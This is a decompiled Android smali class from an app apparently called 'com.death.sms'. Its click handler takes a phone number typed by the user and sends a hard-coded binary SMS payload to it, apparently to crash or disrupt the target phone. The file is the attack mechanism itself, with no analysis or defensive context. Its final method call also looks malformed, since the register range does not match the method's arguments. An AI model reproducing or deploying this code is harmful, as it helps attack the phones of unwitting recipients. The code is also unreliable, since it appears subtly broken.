.class Lcom/death/sms/MainActivity$1;
.super Ljava/lang/Object;
.source "MainActivity.java"

.implements Landroid/view/View$OnClickListener;

.field final synthetic this$0:Lcom/death/sms/MainActivity;

.method constructor <init>(Lcom/death/sms/MainActivity;)V
    .locals 0
    iput-object p1, p0, Lcom/death/sms/MainActivity$1;->this$0:Lcom/death/sms/MainActivity;
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public onClick(Landroid/view/View;)V
    .locals 7

    iget-object p1, p0, Lcom/death/sms/MainActivity$1;->this$0:Lcom/death/sms/MainActivity;
    iget-object v0, p1, Lcom/death/sms/MainActivity;->numberField:Landroid/widget/EditText;

    invoke-virtual {v0}, Landroid/widget/EditText;->getText()Landroid/text/Editable;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Object;->toString()Ljava/lang/String;
    move-result-object v0

    invoke-static {v0}, Landroid/telephony/PhoneNumberUtils;->stripSeparators(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0

    const-string v2, "0106888080800000BE"
    invoke-static {v2}, Lcom/death/sms/PduHelper;->hexToBytes(Ljava/lang/String;)[B
    move-result-object v2

    invoke-static {}, Landroid/telephony/SmsManager;->getDefault()Landroid/telephony/SmsManager;
    move-result-object v3

    const/4 v4, 0x0
    const/4 v5, 0x0
    const/4 v6, 0x0
    move-object v1, v0
    invoke-virtual/range {v3 .. v6}, Landroid/telephony/SmsManager;->sendDataMessage(Ljava/lang/String;Ljava/lang/String;S[B[Landroid/app/PendingIntent;[Landroid/app/PendingIntent;)V

    return-void
.end method
